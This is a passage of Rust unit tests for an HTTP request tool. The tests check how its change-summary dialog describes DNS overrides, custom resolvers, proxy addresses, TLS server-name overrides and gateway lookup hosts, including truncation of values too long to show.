        within.settings.resolver = Some(ResolverMode::Custom { nameservers: vec![String::from("192.0.2.53:53"); MAX_ADDRESSES] });
        let f = facts(&within);
        assert_eq!(f.unshowable, None);
        assert!(f.dns.as_deref().unwrap().starts_with(&format!("{} → 192.0.2.1, ", at(MAX_HOST_CHARS))), "{:?}", f.dns);

        let overrides = [
            DnsOverride { host: at(MAX_HOST_CHARS + 1), addresses: vec!["192.0.2.1".into()] },
            DnsOverride { host: "far.example".into(), addresses: vec![String::from("192.0.2.1"); MAX_ADDRESSES + 1] },
            DnsOverride { host: "far.example".into(), addresses: vec!["1".repeat(MAX_ADDRESS_CHARS + 1)] },
        ];
        for d in overrides {
            let mut past = spec.clone();
            past.settings.dns_overrides.push(d);
            let f = facts(&past);
            assert!(f.unshowable.as_deref().is_some_and(|w| w.starts_with("the DNS override for “")), "{:?}", f.unshowable);
            assert_eq!(f.dns.as_deref(), Some("an override too long to show"));
        }

        let mut past = spec.clone();
        let servers = vec![String::from("192.0.2.53:53"); MAX_ADDRESSES + 1];
        past.settings.resolver = Some(ResolverMode::Custom { nameservers: servers.clone() });
        assert_eq!(facts(&past).unshowable.as_deref(), Some("the servers of the custom DNS resolver"));
        assert_eq!(resolver_fact(&ResolverMode::Custom { nameservers: servers }), "DNS servers too long to show");

        let within = through(spec.clone(), &corp_proxy(&format!("{}:8080", at(MAX_PROXY_ADDRESS_CHARS - 5))));
        assert_eq!(Facts::of(&within).unshowable, None);
        let past = through(spec.clone(), &corp_proxy(&format!("{}:8080", at(MAX_PROXY_ADDRESS_CHARS - 4))));
        let f = Facts::of(&past);
        assert_eq!(f.unshowable.as_deref(), Some("the address of the proxy “Corp”"));
        assert!(f.proxy.as_deref().unwrap().ends_with("(HTTP proxy with an address too long to show)"), "{:?}", f.proxy);

        let mut sni = tls_ctx("Lab");
        sni.tls_profiles[0].server_name_override = Some(at(MAX_HOST_CHARS + 1));
        let f = Facts::of(&sni);
        assert_eq!(f.unshowable.as_deref(), Some("the server name (SNI) override of the TLS profile “Lab”"));
        assert!(f.tls.as_deref().unwrap().contains(", server name (SNI) override too long to show"), "{:?}", f.tls);
    }

    /// A custom DNS resolver is named with its servers on its own line, not
    /// folded into the line for other connection settings: it answers for
    /// every host no DNS override covers.
    #[test]
    fn a_custom_dns_resolver_is_named() {
        let mut saved = RequestSpec::http("GET", "http://billing.internal/v1");
        saved.auth = AuthConfig::None;
        let mut draft = saved.clone();
        draft.settings.resolver = Some(ResolverMode::Custom { nameservers: vec!["192.0.2.53:53".into(), "192.0.2.54:53".into()] });
        let (cs, cd) = (ExecutionContext::standalone(saved), ExecutionContext::standalone(draft));
        let (fs, fd) = (Facts::of(&cs), Facts::of(&cd));
        let named = "DNS resolver: the DNS servers 192.0.2.53:53, 192.0.2.54:53";
        let lines = changes(&Binding::of(&cd), &fd, &Binding::of(&cs), &fs).lines;
        assert!(lines.contains(&format!("{named} (saved: the system resolver)")), "{lines:?}");
        assert!(!lines.iter().any(|l| l.starts_with("Other connection settings")), "{lines:?}");
        let back = changes(&Binding::of(&cs), &fs, &Binding::of(&cd), &fd).lines;
        assert!(
            back.contains(&"DNS resolver: the system resolver (saved: the DNS servers 192.0.2.53:53, 192.0.2.54:53)".to_string()),
            "{back:?}"
        );
        assert!(alone(&Binding::of(&cd), &fd).contains(&named.to_string()));
        assert!(!alone(&Binding::of(&cs), &fs).iter().any(|l| l.starts_with("DNS resolver")));
    }

    /// A dialog that names a gateway lookup names the request's DNS
    /// overrides for the lookup's hosts whole, however many others come
    /// first, and says when its TLS profile adds trust roots, which the
    /// lookup trusts too.
    #[test]
    fn a_lookup_line_names_its_hosts_dns_overrides_and_added_roots() {
        let mut ctx = tls_ctx("Lab CA");
        ctx.spec.url = "https://gw.example/probe".into();
        ctx.tls_profiles[0].extra_roots_pem = vec!["-----BEGIN CERTIFICATE-----\nAA==\n-----END CERTIFICATE-----".into()];
        let entry = |host: &str, addr: &str| DnsOverride { host: host.into(), addresses: vec![addr.into()] };
        let mut dns: Vec<DnsOverride> = ["a.example", "b.example", "c.example"].iter().map(|h| entry(h, "127.0.0.1")).collect();
        dns.push(entry("ADMIN.example", "192.0.2.66"));
        dns.push(entry("d.example", "127.0.0.1"));
        ctx.settings_layers.push(("run".into(), anvil_domain::settings::SettingsOverrides { dns_overrides: dns, ..Default::default() }));
        ctx.integrations.push(gateway(Id::new(), "gw.example", SensitiveValue::template("{{token}}")));

        let facts = Facts::of(&ctx);
        let dns = facts.dns.as_deref().unwrap();
        assert!(dns.contains("ADMIN.example → 192.0.2.66 (a gateway lookup host)"), "{dns}");
        assert!(dns.contains("a.example → 127.0.0.1") && dns.ends_with("and 1 more"), "{dns}");
        assert!(facts.tls.as_deref().unwrap().ends_with(", adds trusted root certificates"), "{:?}", facts.tls);
        let lookup = facts.lookup.as_deref().unwrap();
        assert!(lookup.contains("https://admin.example:9443"), "{lookup}");
        assert!(lookup.contains("DNS overrides for the gateway's hosts: ADMIN.example → 192.0.2.66"), "{lookup}");
        assert!(!lookup.contains("a.example"), "{lookup}");
        assert!(lookup.contains("“Lab CA” adds trusted root certificates"), "{lookup}");
        let lines = alone(&Binding::of(&ctx), &facts);
        assert!(lines.iter().any(|l| l.starts_with("DNS overrides: ") && l.contains("ADMIN.example")), "{lines:?}");

        // Without a lookup the summary is as before: three named, the rest
        // counted.
        ctx.integrations.clear();
        let facts = Facts::of(&ctx);
        let dns = facts.dns.as_deref().unwrap();
        assert!(!dns.contains("ADMIN.example") && dns.ends_with("and 2 more"), "{dns}");
        assert!(facts.lookup.is_none());
    }
}
